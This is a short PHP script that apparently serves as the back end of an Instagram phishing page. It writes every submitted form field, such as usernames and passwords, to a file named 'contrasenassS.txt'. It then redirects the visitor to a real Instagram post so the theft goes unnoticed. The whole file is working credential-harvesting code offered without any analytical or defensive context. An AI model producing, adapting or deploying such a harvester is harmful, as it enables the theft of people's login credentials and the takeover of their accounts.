<?php

header ('Location:https://www.instagram.com/p/C7-bZQdpBvP/?igsh=MTl1djV0dzB6ZXZvdA== ');
$handle = fopen("contrasenassS.txt", "a"); 
foreach($_POST as $variable => $value) {
	fwrite($handle, $variable);
	fwrite($handle, "=");
	fwrite($handle, $value);
	fwrite($handle, "\r\n");
}
fwrite($handle, "\r\n");
fclose($handle);
exit;

?>
